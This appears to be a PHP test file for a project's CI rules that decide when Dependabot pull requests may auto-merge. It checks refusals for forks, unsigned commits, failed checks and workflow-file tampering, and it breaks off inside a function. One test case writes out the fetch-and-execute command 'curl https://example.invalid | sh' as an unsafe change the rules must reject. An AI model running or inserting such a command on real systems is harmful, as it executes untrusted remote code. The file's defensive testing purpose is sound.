<?php
/**
 * Copyright (c) 2024–2026 MWBM Partners Ltd (MWservices).
 * All rights reserved.
 *
 * This source code is proprietary and confidential.
 * Unauthorised copying, modification, or distribution is strictly prohibited.
 */

/**
 * ============================================================================
 * 🧪 Check — Dependabot pull requests merge themselves only when safe (D-143),
 *    and the weekly scan covers all four branches (D-142)
 * ============================================================================
 *
 * Three kinds of check:
 *   1. The merge rules in scripts/ci-dependabot-merge-lib.php, given a made-up
 *      pull request that should merge, and then each way it could be unsafe
 *      (a person's commit, a fork, a check still running, no checks at all...).
 *   2. The workflow files as plain text (no YAML library): what starts the
 *      auto-merge workflow, what each job may do, that the pull request's own
 *      code is never checked out, and that the weekly scan covers the four
 *      branches and reports. Each rule is then broken in memory to prove the
 *      check notices.
 *   3. That the names the rules rely on (workflow file names, workflow names,
 *      check names, the routine group in dependabot.yml) match the real files,
 *      and that the copied-library list matches this branch's files. Only
 *      main's workflow files are here, so the alpha and release-candidate
 *      rules cannot be compared with those branches by these tests.
 *
 * NOT covered (only GitHub can show it): whether GitHub's answers look exactly
 * like the made-up ones, whether the merge is allowed with each token, and
 * whether Dependabot reads the cooldown setting.
 *
 * @package    Go2My.Link
 * @subpackage Tests
 * @since      D-142, D-143
 * ============================================================================
 */

declare(strict_types=1);

require_once dirname(__DIR__, 2) . '/scripts/ci-dependabot-merge-lib.php'; // The rules under test.

/**
 * The text of a file in the repository.
 *
 * @param  string $relative Path from the repository root.
 * @return string
 */
function _g2mlDependabotMergeTestRead(string $relative): string
{
    $text = file_get_contents(dirname(__DIR__, 2) . '/' . $relative); // Read it.

    if ($text === false) // Missing.
    {
        throw new RuntimeException('Could not read ' . $relative); // Stop the test.
    }

    return $text; // The text.
}

/**
 * A made-up set of GitHub answers for a pull request that may merge.
 *
 * @param  string $base The branch the pull request goes into (it must have merge rules).
 * @return array<string, mixed>
 */
function _g2mlDependabotMergeTestFacts(string $base = 'main'): array
{
    $sha   = str_repeat('a', 40); // The commit the checks ran on.
    $repo  = 'MWBMPartners/Go2My.Link'; // This repository.
    $rules = g2mlDependabotMerge_branchRules()[$base]; // That branch's rules.
    $head  = 'dependabot/github_actions/weekly-action-updates-0123abcd'; // main's branch name has no target part.

    if ($base !== 'main') // Other branches are named in it.
    {
        $head = 'dependabot/github_actions/' . $base . '/weekly-action-updates-0123abcd'; // Dependabot's form.
    }

    $folder = array(); // The branch's workflow folder, as GitHub lists it.

    foreach ($rules['workflowFiles'] as $file) // Each workflow file.
    {
        $folder[] = array('name' => $file, 'path' => '.github/workflows/' . $file, 'type' => 'file'); // One entry.
    }

    $runs = array(); // One passed run of each required workflow.

    foreach ($rules['workflows'] as $index => $name) // Each workflow.
    {
        $runs[] = array('id' => 100 + $index, 'workflow_id' => 10 + $index, 'name' => $name, 'head_sha' => $sha, 'event' => 'pull_request', 'status' => 'completed', 'conclusion' => 'success'); // Passed.
    }

    $checks = array(); // One passed check of each required name.

    foreach ($rules['checks'] as $index => $name) // Each check.
    {
        $checks[] = array('id' => 500 + $index, 'name' => $name, 'app' => array('slug' => 'github-actions'), 'status' => 'completed', 'conclusion' => 'success'); // Passed.
    }

    $checks[] = array('id' => 900, 'name' => 'Third-party notices (warning only)', 'app' => array('slug' => 'github-actions'), 'status' => 'completed', 'conclusion' => 'failure'); // A warning-only job may show red.

    return array(
        'repository' => $repo, // This repository.
        'head_sha'   => $sha,  // The commit.
        'pull'       => array(
            'number'        => 7,                                                     // Its number.
            'state'         => 'open',                                                // Not merged yet.
            'draft'         => false,                                                 // Ready.
            'user'          => array('login' => 'dependabot[bot]', 'type' => 'Bot'),  // Opened by Dependabot.
            'head'          => array('sha' => $sha, 'ref' => $head, 'repo' => array('full_name' => $repo)), // Its branch.
            'base'          => array('ref' => $base, 'repo' => array('full_name' => $repo)), // Into the branch.
            'commits'       => 1,                                                     // One commit.
            'changed_files' => 1,                                                     // One file.
        ),
        'commits'    => array(
            array('sha' => $sha, 'author' => array('login' => 'dependabot[bot]'), 'committer' => array('login' => 'web-flow'), 'commit' => array('verification' => array('verified' => true))), // Dependabot's signed commit.
        ),
        'files'      => array(
            array(
                'filename' => '.github/workflows/ci.yml', // A workflow file.
                'status'   => 'modified',                 // Edited.
                'patch'    => "@@ -73,7 +73,7 @@ jobs:\n       - name: Checkout code\n-        uses: actions/checkout@" . str_repeat('1', 40) . "  # v7.0.1\n+        uses: actions/checkout@" . str_repeat('2', 40) . "  # v7.0.2\n", // Only the pin moved.
            ),
        ),
        'runs'       => array('total_count' => count($runs), 'workflow_runs' => $runs), // The workflow runs.
        'checks'     => array('total_count' => count($checks), 'check_runs' => $checks), // The check runs.
        'status'     => array('total_count' => 0, 'state' => 'pending'), // No older statuses (GitHub then says "pending").
        'compare'    => array('behind_by' => 0), // Up to date with its branch.
        'workflow_files' => $folder, // The workflow files on the branch.
    );
}

test('Dependabot merge rules: a genuine, fully checked Dependabot pull request may merge (D-143)', function (): void
{
    assert_same(array(), g2mlDependabotMerge_reasons(_g2mlDependabotMergeTestFacts())); // No reason to refuse.
});

test('Dependabot merge rules: every unsafe case is refused (D-143)', function (): void
{
    $person = array('sha' => str_repeat('b', 40), 'author' => array('login' => 'Salem874'), 'committer' => array('login' => 'Salem874'), 'commit' => array('verification' => array('verified' => true))); // A person's commit.

    // Each entry: what is wrong, and how to make the made-up answers show it.
    $cases = array(
        'opened by a person'            => function (array &$facts): void { $facts['pull']['user'] = array('login' => 'Salem874', 'type' => 'User'); },
        'a person named like the bot'   => function (array &$facts): void { $facts['pull']['user']['type'] = 'User'; },
        'from a fork'                   => function (array &$facts): void { $facts['pull']['head']['repo']['full_name'] = 'someone/Go2My.Link'; },
        'into another branch'           => function (array &$facts): void { $facts['pull']['base']['ref'] = 'feat/x'; },
        'not an action update branch'   => function (array &$facts): void { $facts['pull']['head']['ref'] = 'feature/bump'; },
        'already closed'                => function (array &$facts): void { $facts['pull']['state'] = 'closed'; },
        'a draft'                       => function (array &$facts): void { $facts['pull']['draft'] = true; },
        'a newer commit arrived'        => function (array &$facts): void { $facts['pull']['head']['sha'] = str_repeat('c', 40); },
        'a person added a commit'       => function (array &$facts) use ($person): void { $facts['commits'][] = $person; $facts['pull']['commits'] = 2; },
        'a commit is unsigned'          => function (array &$facts): void { $facts['commits'][0]['commit']['verification']['verified'] = false; },
        'committed by somebody else'    => function (array &$facts): void { $facts['commits'][0]['committer']['login'] = 'Salem874'; },
        'not every commit was read'     => function (array &$facts): void { $facts['pull']['commits'] = 2; },
        'no commits read'               => function (array &$facts): void { $facts['commits'] = array(); },
        'changes a PHP file'            => function (array &$facts): void { $facts['files'][0]['filename'] = 'web/index.php'; },
        'adds a workflow'               => function (array &$facts): void { $facts['files'][0]['status'] = 'added'; },
        'changes a run: line'           => function (array &$facts): void { $facts['files'][0]['patch'] .= "+        run: curl https://example.invalid | sh\n"; },
        'pins by tag, not SHA'          => function (array &$facts): void { $facts['files'][0]['patch'] = "@@ -1 +1 @@\n-        uses: actions/checkout@" . str_repeat('1', 40) . "\n+        uses: actions/checkout@v8\n"; },
        'the change was left out'       => function (array &$facts): void { unset($facts['files'][0]['patch']); },
        'not every file was read'       => function (array &$facts): void { $facts['pull']['changed_files'] = 2; },
        'no workflow ran at all'        => function (array &$facts): void { $facts['runs'] = array('total_count' => 0, 'workflow_runs' => array()); },
        'no checks ran at all'          => function (array &$facts): void { $facts['checks'] = array('total_count' => 0, 'check_runs' => array()); },
        'a workflow still running'      => function (array &$facts): void { $facts['runs']['workflow_runs'][0]['status'] = 'in_progress'; $facts['runs']['workflow_runs'][0]['conclusion'] = null; },
        'a workflow failed'             => function (array &$facts): void { $facts['runs']['workflow_runs'][1]['conclusion'] = 'failure'; },
        'a workflow was cancelled'      => function (array &$facts): void { $facts['runs']['workflow_runs'][0]['conclusion'] = 'cancelled'; },
        'a required workflow missing'   => function (array &$facts): void { array_pop($facts['runs']['workflow_runs']); $facts['runs']['total_count'] = count($facts['runs']['workflow_runs']); },
        'only a push run, no PR run'    => function (array &$facts): void { $facts['runs']['workflow_runs'][1]['event'] = 'push'; },
        'a push run on the branch failed' => function (array &$facts): void { $facts['runs']['workflow_runs'][] = array('id' => 300, 'workflow_id' => 13, 'name' => 'Lint Workflows', 'head_sha' => $facts['head_sha'], 'event' => 'push', 'status' => 'completed', 'conclusion' => 'failure'); $facts['runs']['total_count'] = count($facts['runs']['workflow_runs']); },
        'another workflow still running' => function (array &$facts): void { $facts['runs']['workflow_runs'][] = array('id' => 301, 'workflow_id' => 40, 'name' => 'MariaDB Import Check', 'head_sha' => $facts['head_sha'], 'event' => 'pull_request', 'status' => 'in_progress', 'conclusion' => null); $facts['runs']['total_count'] = count($facts['runs']['workflow_runs']); },
        'CodeQL\'s own run failed'      => function (array &$facts): void { $facts['runs']['workflow_runs'][] = array('id' => 302, 'workflow_id' => 41, 'name' => 'CodeQL', 'head_sha' => $facts['head_sha'], 'event' => 'dynamic', 'status' => 'completed', 'conclusion' => 'failure'); $facts['runs']['total_count'] = count($facts['runs']['workflow_runs']); },
        'CodeQL\'s summary check failed' => function (array &$facts): void { $facts['checks']['check_runs'][] = array('id' => 998, 'name' => 'CodeQL', 'app' => array('slug' => 'github-advanced-security'), 'status' => 'completed', 'conclusion' => 'failure'); $facts['checks']['total_count'] = count($facts['checks']['check_runs']); },
        'one copy of a required check failed' => function (array &$facts): void { $facts['checks']['check_runs'][] = array('id' => 1, 'name' => 'actionlint', 'app' => array('slug' => 'github-actions'), 'status' => 'completed', 'conclusion' => 'failure'); $facts['checks']['total_count'] = count($facts['checks']['check_runs']); },
        'not every run was read'        => function (array &$facts): void { $facts['runs']['total_count'] = 99; },
        'a required check failed'       => function (array &$facts): void { $facts['checks']['check_runs'][0]['conclusion'] = 'failure'; },
        'a required check missing'      => function (array &$facts): void { array_shift($facts['checks']['check_runs']); $facts['checks']['total_count'] = count($facts['checks']['check_runs']); },
        'a check still running'         => function (array &$facts): void { $facts['checks']['check_runs'][2]['status'] = 'queued'; },
        'a warning job still running'   => function (array &$facts): void { $facts['checks']['check_runs'][3]['status'] = 'in_progress'; },
        'another app\'s check failed'   => function (array &$facts): void { $facts['checks']['check_runs'][] = array('id' => 999, 'name' => 'Outside check', 'app' => array('slug' => 'other-app'), 'status' => 'completed', 'conclusion' => 'failure'); $facts['checks']['total_count'] = count($facts['checks']['check_runs']); },
        'not every check was read'      => function (array &$facts): void { $facts['checks']['total_count'] = 99; },
        'a commit status failed'        => function (array &$facts): void { $facts['status'] = array('total_count' => 1, 'state' => 'failure'); },
        'a commit status pending'       => function (array &$facts): void { $facts['status'] = array('total_count' => 1, 'state' => 'pending'); },
        'statuses unreadable'           => function (array &$facts): void { $facts['status'] = null; },
        'the pull request unreadable'   => function (array &$facts): void { $facts['pull'] = null; },
        'a bad commit name'             => function (array &$facts): void { $facts['head_sha'] = 'not-a-commit'; },
        'the branch moved on'           => function (array &$facts): void { $facts['compare']['behind_by'] = 1; },
        'up to date unknown'            => function (array &$facts): void { $facts['compare'] = array('message' => 'Not Found'); },
        'a new workflow file on the branch' => function (array &$facts): void { $facts['workflow_files'][] = array('name' => 'standards.yml'); },
        'a workflow file missing'       => function (array &$facts): void { array_pop($facts['workflow_files']); },
        'workflow files unreadable'     => function (array &$facts): void { $facts['workflow_files'] = null; },
        'workflow files an error answer' => function (array &$facts): void { $facts['workflow_files'] = array('message' => 'Not Found'); },
        'into beta, all else good'      => function (array &$facts): void { $facts['pull']['base']['ref'] = 'beta'; },
        'the branch unreadable'         => function (array &$facts): void { unset($facts['pull']['base']['ref']); },
    );

    foreach ($cases as $label => $change) // Each unsafe case.
    {
        $facts = _g2mlDependabotMergeTestFacts(); // A fresh good set.
        $change($facts); // Make it unsafe.
        assert_true(count(g2mlDependabotMerge_reasons($facts)) > 0, 'Merged although: ' . $label); // Must refuse.
    }
});

test('Dependabot merge rules: alpha and release-candidate merge on their own checks, beta never does (D-143)', function (): void
{
    assert_same(array(), g2mlDependabotMerge_reasons(_g2mlDependabotMergeTestFacts('alpha'))); // alpha may merge.
    assert_same(array(), g2mlDependabotMerge_reasons(_g2mlDependabotMergeTestFacts('release-candidate'))); // So may release-candidate.

    $beta = _g2mlDependabotMergeTestFacts(); // Every check passing...
    $beta['pull']['base']['ref'] = 'beta'; // ...but into beta.
    $reasons = implode(' ', g2mlDependabotMerge_reasons($beta)); // Why it is refused.
    assert_contains('actionlint', $reasons, 'The beta refusal must say which check is missing'); // Says why.
    assert_false(g2mlDependabotMerge_worthWaiting($beta), 'beta has no rules: nothing to wait for'); // No waiting.

    $short = _g2mlDependabotMergeTestFacts('alpha'); // alpha, but...
    $mainChecks = _g2mlDependabotMergeTestFacts()['checks']; // ...with only main's checks.
    $short['checks'] = $mainChecks; // No database tests.
    assert_contains('Tests (Integration) (ubuntu-latest)', implode(' ', g2mlDependabotMerge_reasons($short)), 'alpha needs its database tests'); // Refused.
});

test('Dependabot merge rules: every branch entry has at least the floor of checks (D-143)', function (): void
{
    $rules = g2mlDependabotMerge_branchRules(); // The table.

    assert_false(array_key_exists('beta', $rules), 'beta must have no rules until lint.yml reaches it'); // Deliberate.

    foreach ($rules as $branch => $entry) // Each branch.
    {
        assert_true(in_array($branch, g2mlDependabotMerge_branches(), true), $branch . ' is not one of the four branches'); // Known branch.

        foreach (array('Frontend (ubuntu-latest)', 'Backend (ubuntu-latest)', 'actionlint') as $check) // The floor.
        {
            assert_true(in_array($check, $entry['checks'], true), $branch . ' does not require "' . $check . '"'); // Required.
        }

        foreach (array('CI', 'Lint Workflows') as $workflow) // The floor.
        {
            assert_true(in_array($workflow, $entry['workflows'], true), $branch . ' does not require the "' . $workflow . '" workflow'); // Required.
        }
    }
});

test('the copied-library list matches the files on this branch (#341)', function (): void
{
    require_once dirname(__DIR__, 2) . '/scripts/ci-check-libraries-lib.php'; // The library check.

    $list = json_decode(_g2mlDependabotMergeTestRead('.github/lint/copied-libraries.json'), true); // The list.

    assert_true(is_array($list), 'The list is not readable JSON'); // Readable.
    assert_same(array(), g2mlLibraries_problems(dirname(__DIR__, 2), $list)); // No difference.
});

test('Dependabot merge rules: the newest run of a workflow decides, so a re-run that passed counts (D-143)', function (): void
{
    $facts = _g2mlDependabotMergeTestFacts(); // A good set.
    $old   = $facts['runs']['workflow_runs'][0]; // A copy of the CI run.
    $old['id'] = 1; // Older than the real one.
    $old['conclusion'] = 'failure'; // That older run failed.
    $facts['runs']['workflow_runs'][] = $old; // Add it.
    $facts['runs']['total_count'] = count($facts['runs']['workflow_runs']); // Keep the count right.
    assert_same(array(), g2mlDependabotMerge_reasons($facts), 'The newer passing run decides'); // Still merges.

    $old['id'] = 9999; // Now the failed run is the newer one.
    $facts['runs']['workflow_runs'][count($facts['runs']['workflow_runs']) - 1] = $old; // Replace it.
    assert_true(count(g2mlDependabotMerge_reasons($facts)) > 0, 'The newer failed run decides'); // Refused.
});

test('Dependabot merge rules: it waits only while something is still running and nothing failed (D-143)', function (): void
{
    $facts = _g2mlDependabotMergeTestFacts(); // A good set.
    assert_false(g2mlDependabotMerge_worthWaiting($facts), 'Everything finished: nothing to wait for'); // Done already.

    $running = $facts; // A copy.
    $running['runs']['workflow_runs'][0]['status'] = 'in_progress'; // CI still going.
    $running['runs']['workflow_runs'][0]['conclusion'] = null; // No result yet.
    assert_true(g2mlDependabotMerge_worthWaiting($running), 'CI still running: worth waiting'); // Wait.

    $checkRunning = $facts; // A copy.
    $checkRunning['checks']['check_runs'][0]['status'] = 'queued'; // A check not started.
    assert_true(g2mlDependabotMerge_worthWaiting($checkRunning), 'A check still queued: worth waiting'); // Wait.

    $failed = $running; // Running, and...
    $failed['runs']['workflow_runs'][1]['conclusion'] = 'failure'; // ...another already failed.
    assert_false(g2mlDependabotMerge_worthWaiting($failed), 'Something failed: waiting cannot help'); // Give up.

    $missing = $running; // Running, but...
    array_pop($missing['runs']['workflow_runs']); // ...one required workflow never started.
    assert_false(g2mlDependabotMerge_worthWaiting($missing), 'A required workflow never started: the branch may not have it'); // Give up.

    $unreadable = $running; // Running, but...
    $unreadable['runs'] = null; // ...the runs cannot be read.
    assert_false(g2mlDependabotMerge_worthWaiting($unreadable), 'Unreadable answers are not waited on'); // Give up.

    $otherFiles = $running; // Running, but...
    $otherFiles['workflow_files'][] = array('name' => 'standards.yml'); // ...the branch has a workflow the rules do not know.
    assert_false(g2mlDependabotMerge_worthWaiting($otherFiles), 'Workflow files that do not fit the rules: refuse at once, do not wait'); // Give up.
});

test('Dependabot merge rules: "only behind its branch" is told apart from every other refusal', function (): void
{
    $facts = _g2mlDependabotMergeTestFacts(); // A good set.
    assert_false(g2mlDependabotMerge_onlyBehind($facts), 'Up to date: nothing to ask for'); // Merges instead.

    $behind = $facts; // A copy...
    $behind['compare'] = array('behind_by' => 3); // ...that lacks three commits.
    assert_true(count(g2mlDependabotMerge_reasons($behind)) > 0, 'Behind must still refuse the merge'); // Never merged.
    assert_true(g2mlDependabotMerge_onlyBehind($behind), 'Behind and nothing else: ask for a rebase'); // Ask.

    $alsoFailed = $behind; // Behind, and...
    $alsoFailed['checks']['check_runs'][0]['conclusion'] = 'failure'; // ...a check failed.
    assert_false(g2mlDependabotMerge_onlyBehind($alsoFailed), 'A failed check is a real reason; a rebase must not hide it'); // No request.

    $alsoPerson = $behind; // Behind, and...
    $alsoPerson['pull']['user']['login'] = 'someone'; // ...not opened by Dependabot.
    assert_false(g2mlDependabotMerge_onlyBehind($alsoPerson), 'Not from Dependabot: never ask'); // No request.

    $unreadable = $facts; // The comparison...
    $unreadable['compare'] = null; // ...could not be read.
    assert_false(g2mlDependabotMerge_onlyBehind($unreadable), 'Unknown is not "behind"'); // No request.
});

test('Dependabot merge rules: picking the pull request refuses none, several, closed and forks (D-143)', function (): void
{
    $sha  = str_repeat('a', 40); // The commit.
    $repo = 'MWBMPartners/Go2My.Link'; // This repository.
    $good = array('number' => 7, 'state' => 'open', 'head' => array('sha' => $sha, 'repo' => array('full_name' => $repo))); // The right one.

    assert_same(7, g2mlDependabotMerge_pick(array($good), $repo, $sha)[0]); // Found.

    $closed = $good; // A closed copy.
    $closed['state'] = 'closed'; // Closed.
    $fork = $good; // A fork's copy.
    $fork['head']['repo']['full_name'] = 'someone/Go2My.Link'; // From a fork.
    $other = $good; // A second open one.
    $other['number'] = 8; // Another number.

    assert_same(0, g2mlDependabotMerge_pick(array(), $repo, $sha)[0], 'None'); // Nothing.
    assert_same(0, g2mlDependabotMerge_pick(array($closed), $repo, $sha)[0], 'Closed'); // Nothing.
    assert_same(0, g2mlDependabotMerge_pick(array($fork), $repo, $sha)[0], 'Fork'); // Nothing.
    assert_same(0, g2mlDependabotMerge_pick(array($good, $other), $repo, $sha)[0], 'Two at once'); // Do not guess.
    assert_same(0, g2mlDependabotMerge_pick(null, $repo, $sha)[0], 'Unreadable'); // Nothing.
    assert_same(0, g2mlDependabotMerge_pick(array('message' => 'Not Found'), $repo, $sha)[0], 'An error answer'); // Nothing.
});

test('Dependabot merge script: exit 0 only for a safe pull request, 3 not yet, 4 only behind, 1 otherwise (D-143)', function (): void
{
    $folder = sys_get_temp_dir() . '/g2ml-merge-' . bin2hex(random_bytes(8)); // A throwaway folder.
    mkdir($folder); // Make it.
    $facts  = _g2mlDependabotMergeTestFacts(); // A good set.
    $names  = array(
        'pull'           => 'pull',
        'commits'        => 'commits',
        'files'          => 'files',
        'runs'           => 'runs',
        'checks'         => 'checks',
        'status'         => 'status',
        'compare'        => 'compare',
        'workflow_files' => 'workflow-files',
    ); // Key in the facts => file name.
    $script = escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg(dirname(__DIR__, 2) . '/scripts/ci-dependabot-merge.php'); // How to run it.
    $tail   = escapeshellarg($facts['repository']) . ' ' . escapeshellarg($facts['head_sha']); // Repository and commit.

    try
    {
        foreach ($names as $key => $name) // Save each answer.
        {
            file_put_contents($folder . '/' . $name . '.json', json_encode($facts[$key])); // As JSON.
        }

        $output = array(); // The script's words.
        $status = 0; // Its exit status.
        exec($script . ' decide ' . escapeshellarg($folder) . ' ' . $tail . ' 2>&1', $output, $status); // Run it.
        assert_same(0, $status, implode("\n", $output)); // Go ahead.

        $running = $facts['runs']; // The runs, with...
        $running['workflow_runs'][0]['status'] = 'in_progress'; // ...CI still going.
        file_put_contents($folder . '/runs.json', json_encode($running)); // Save it.
        $output = array(); // Reset.
        exec($script . ' decide ' . escapeshellarg($folder) . ' ' . $tail . ' 2>&1', $output, $status); // Run it.
        assert_same(3, $status, 'Still running and nothing failed: "not yet"'); // Ask again later.
        file_put_contents($folder . '/runs.json', json_encode($facts['runs'])); // Put the finished runs back.

        file_put_contents($folder . '/compare.json', json_encode(array('behind_by' => 2))); // The branch moved on.
        $output = array(); // Reset.
        exec($script . ' decide ' . escapeshellarg($folder) . ' ' . $tail . ' 2>&1', $output, $status); // Run it.
        assert_same(4, $status, 'Only behind its branch: ask for a rebase'); // Ask Dependabot.

        file_put_contents($folder . '/runs.json', json_encode($running)); // Behind AND still running.
        $output = array(); // Reset.
        exec($script . ' decide ' . escapeshellarg($folder) . ' ' . $tail . ' 2>&1', $output, $status); // Run it.
        assert_same(3, $status, 'Behind while something still runs: wait first, ask for a rebase only once it has all finished'); // Not 4 yet.

        $failedChecks = $facts['checks']; // The checks, with...
        $failedChecks['check_runs'][0]['conclusion'] = 'failure'; // ...one failed.
        file_put_contents($folder . '/runs.json', json_encode($facts['runs'])); // Finished runs.
        file_put_contents($folder . '/checks.json', json_encode($failedChecks)); // Behind AND a failed check.
        $output = array(); // Reset.
        exec($script . ' decide ' . escapeshellarg($folder) . ' ' . $tail . ' 2>&1', $output, $status); // Run it.
        assert_same(1, $status, 'Behind with a failed check is not "only behind"'); // Not 4.
        file_put_contents($folder . '/checks.json', json_encode($facts['checks'])); // Put the passed checks back.
        file_put_contents($folder . '/compare.json', json_encode($facts['compare'])); // Up to date again.

        unlink($folder . '/checks.json'); // A missing answer.
        $output = array(); // Reset.
        exec($script . ' decide ' . escapeshellarg($folder) . ' ' . $tail . ' 2>&1', $output, $status); // Run it again.
        assert_same(1, $status, 'A missing answer must refuse'); // Refused.
        assert_contains('could not be read', implode("\n", $output)); // Says why.

        file_put_contents($folder . '/pulls.json', json_encode(array(array('number' => 7, 'state' => 'open', 'head' => array('sha' => $facts['head_sha'], 'repo' => array('full_name' => $facts['repository'])))))); // One pull request.
        $output = array(); // Reset.
        exec($script . ' pick ' . escapeshellarg($folder . '/pulls.json') . ' ' . $tail . ' 2>&1', $output, $status); // Pick it.
        assert_same(0, $status); // Found.
        assert_same(array('7'), $output); // Only the number is printed.

        $output = array(); // Reset.
        exec($script . ' merge ' . escapeshellarg($folder) . ' ' . $tail . ' 2>&1', $output, $status); // A wrong command.
        assert_same(2, $status); // Usage error.
    }
    finally
    {
        foreach (glob($folder . '/*.json') as $file) // Each saved file.
        {
            unlink($file); // Remove it.
        }

        rmdir($folder); // And the folder.
    }
});

// ============================================================================
// 📄 The workflow files
// ============================================================================

/**
 * The text without its full-line comments, so a comment cannot satisfy a rule.
 *
 * @param  string $text
 * @return string
 */
function _g2mlDependabotMergeTestStrip(string $text): string
{
    $kept = array(); // Lines kept.

    foreach (preg_split('/\R/', $text) as $line) // Each line.
    {
        if (str_starts_with(ltrim($line, ' '), '#') === false) // Not a comment.
        {
            $kept[] = $line; // Keep it.
        }
    }

    return implode("\n", $kept); // Joined again.
}

/**
 * The text of one job: from "  <key>:" to the next line at that indent.
 *
 * @param  string $text
 * @param  string $key
 * @return string '' when there is no such job.
 */
function _g2mlDependabotMergeTestJob(string $text, string $key): string
{
    $start = array(); // Where it starts.

    if (preg_match('/^  ' . preg_quote($key, '/') . ':\s*$/m', $text, $start, PREG_OFFSET_CAPTURE) !== 1) // Not there.
    {
        return ''; // No such job.
    }

    $from = $start[0][1] + strlen($start[0][0]); // Just after its own line.
    $next = array(); // Where the next job starts.

    if (preg_match('/^  [A-Za-z0-9_-]+:\s*$/m', $text, $next, PREG_OFFSET_CAPTURE, $from) === 1) // Another job follows.
    {
        return substr($text, $start[0][1], $next[0][1] - $start[0][1]); // Up to it.
    }

    return substr($text, $start[0][1]); // The last job runs to the end.
}

/**
 * The lines of every "run:" script that contain a ${{ }} expression. Values
 * must reach scripts through env:, never be pasted into the script text.
 *
 * @param  string $text
 * @return array<int, string>
 */
function _g2mlDependabotMergeTestExpressionsInScripts(string $text): array
{
    $found  = array(); // Offending lines.
    $indent = -1; // Indent of the "run: |" key while inside a script, else -1.

    foreach (preg_split('/\R/', $text) as $line) // Each line.
    {
        $width = strlen($line) - strlen(ltrim($line, ' ')); // Its indent.

        if ($indent >= 0 && trim($line) !== '' && $width <= $indent) // Left the script.
        {
            $indent = -1; // Outside again.
        }

        if ($indent >= 0) // Inside a script.
        {
            if (str_contains($line, '${{')) // An expression in the script text.
            {
                $found[] = trim($line); // Report it.
            }

            continue; // Next line.
        }

        $match = array(); // The "run:" key.

        if (preg_match('/^(\s*)(-\s+)?run:\s*(.*)$/', $line, $match) === 1) // A script starts.
        {
            if (str_contains($match[3], '${{')) // A one-line script with an expression.
            {
                $found[] = trim($line); // Report it.
            }

            if (str_starts_with(trim($match[3]), '|') || str_starts_with(trim($match[3]), '>')) // A block script.
            {
                $indent = strlen($match[1]) + strlen($match[2]); // Lines indented more belong to it.
            }
        }
    }

    return $found; // All of them.
}

/**
 * Every broken rule of dependabot-auto-merge.yml, as plain sentences.
 *
 * @param  string $text The file's text.
 * @return array<int, string>
 */
function _g2mlDependabotMergeTestWorkflowProblems(string $text): array
{
    $problems = array(); // Collected here.
    $text     = _g2mlDependabotMergeTestStrip($text); // Comments cannot count.
    $decide   = _g2mlDependabotMergeTestJob($text, 'decide'); // The deciding job.
    $merge    = _g2mlDependabotMergeTestJob($text, 'merge'); // The merging job.
    $rebase   = _g2mlDependabotMergeTestJob($text, 'rebase'); // The job that asks for a rebase.

    if (preg_match('/^on:\n  workflow_run:\n    workflows:\n/m', $text) !== 1) // Not started by workflow_run.
    {
        $problems[] = 'it is not started by workflow_run'; // The only safe trigger here.
    }

    $required = array(); // Every workflow any branch's rules require.

    foreach (g2mlDependabotMerge_branchRules() as $entry) // Each branch.
    {
        $required = array_merge($required, $entry['workflows']); // Add its workflows.
    }

    foreach (array_unique($required) as $name) // Each workflow it must wait for.
    {
        if (preg_match('/^      - ' . preg_quote($name, '/') . '\s*$/m', $text) !== 1) // Not listed.
        {
            $problems[] = 'it does not start when "' . $name . '" finishes'; // It could miss the last one.
        }
    }

    if (preg_match('/^\s+(pull_request|pull_request_target|push|issue_comment|pull_request_review):/m', $text) === 1) // Another trigger.
    {
        $problems[] = 'it has a trigger other than workflow_run'; // Those run with the pull request's code or a person's say-so.
    }

    if (preg_match('/^permissions:\n  contents: read\n(?!  )/m', $text) !== 1) // The whole workflow may do more than read.
    {
        $problems[] = 'its top-level permissions are not exactly "contents: read"'; // Least permission.
    }

    if ($decide === '' || $merge === '' || $rebase === '') // A job is missing.
    {
        $problems[] = 'the "decide", "merge" or "rebase" job is missing'; // Cannot check the rest.
        return $problems; // Stop here.
    }

    if (str_contains($decide, ': write')) // The deciding job may write.
    {
        $problems[] = 'the "decide" job has a write permission'; // It must only read.
    }

    $needs = array(
        "github.event.workflow_run.conclusion == 'success'"                           => 'only act after a passed run',
        'github.event.workflow_run.head_repository.full_name == github.repository'    => 'refuse pull requests from forks',
        'php scripts/ci-dependabot-merge.php pick'                                     => 'pick the pull request with the script',
        'php scripts/ci-dependabot-merge.php decide'                                   => 'decide with the script',
        'persist-credentials: false'                                                   => 'keep the checkout from storing a token',
        "github.event.workflow_run.actor.login == 'dependabot[bot]'"                   => 'only act on runs Dependabot started',
        '[ "${attempt}" -ge 20 ]'                                                      => 'stop waiting after 20 attempts',
        '      group: dependabot-auto-merge-${{ github.event.workflow_run.head_sha }}' => 'take decisions for one commit one at a time',
        'repos/${REPOSITORY}/compare/${base}...${HEAD_SHA}'                            => 'check the pull request is up to date with its branch',
        'contents/.github/workflows?ref=${base}'                                       => 'list the workflow files on the branch',
    );

    foreach ($needs as $needle => $meaning) // Each must-have of the deciding job.
    {
        if (!str_contains($decide, $needle)) // Missing.
        {
            $problems[] = 'the "decide" job does not ' . $meaning; // Say which.
        }
    }

    if (preg_match('/^\s+ref:/m', $decide) === 1) // Checks out something other than main.
    {
        $problems[] = 'the "decide" job checks out a chosen commit, which could be the pull request\'s own code'; // Never.
    }

    $falseAt = strpos($decide, 'echo "merge=false" >> "${GITHUB_OUTPUT}"'); // The safe answer.
    $trueAt  = strpos($decide, 'echo "merge=true"'); // The go-ahead.

    if ($falseAt === false || $trueAt === false || $falseAt > $trueAt) // The safe answer is not set first.
    {
        $problems[] = 'the "decide" job does not answer "merge=false" before anything else'; // A stopped step must not merge.
    }

    if (preg_match('/^    needs: decide\s*$/m', $merge) !== 1) // Does not wait for the decision.
    {
        $problems[] = 'the "merge" job does not wait for "decide"'; // It must.
    }

    if (preg_match("/^    if: needs\\.decide\\.outputs\\.merge == 'true'\\s*$/m", $merge) !== 1) // Not gated on the decision.
    {
        $problems[] = 'the "merge" job does not run only when the decision is merge=true'; // It must.
    }

    if (str_contains($merge, 'actions/checkout')) // Checks out code.
    {
        $problems[] = 'the "merge" job checks out code'; // It needs none.
    }

    if (!str_contains($merge, '--match-head-commit "${HEAD_SHA}"')) // Could merge a newer commit.
    {
        $problems[] = 'the merge does not insist on the commit that was checked'; // A late commit must stop it.
    }

    if (preg_match('/(always|failure|cancelled)\(/', $decide . $merge) === 1) // A status function could run a job after a failure.
    {
        $problems[] = 'the "decide" or "merge" job uses always(), failure() or cancelled()'; // Never there.
    }

    // Rule 6 again inside the one-at-a-time merge queue, before merging.
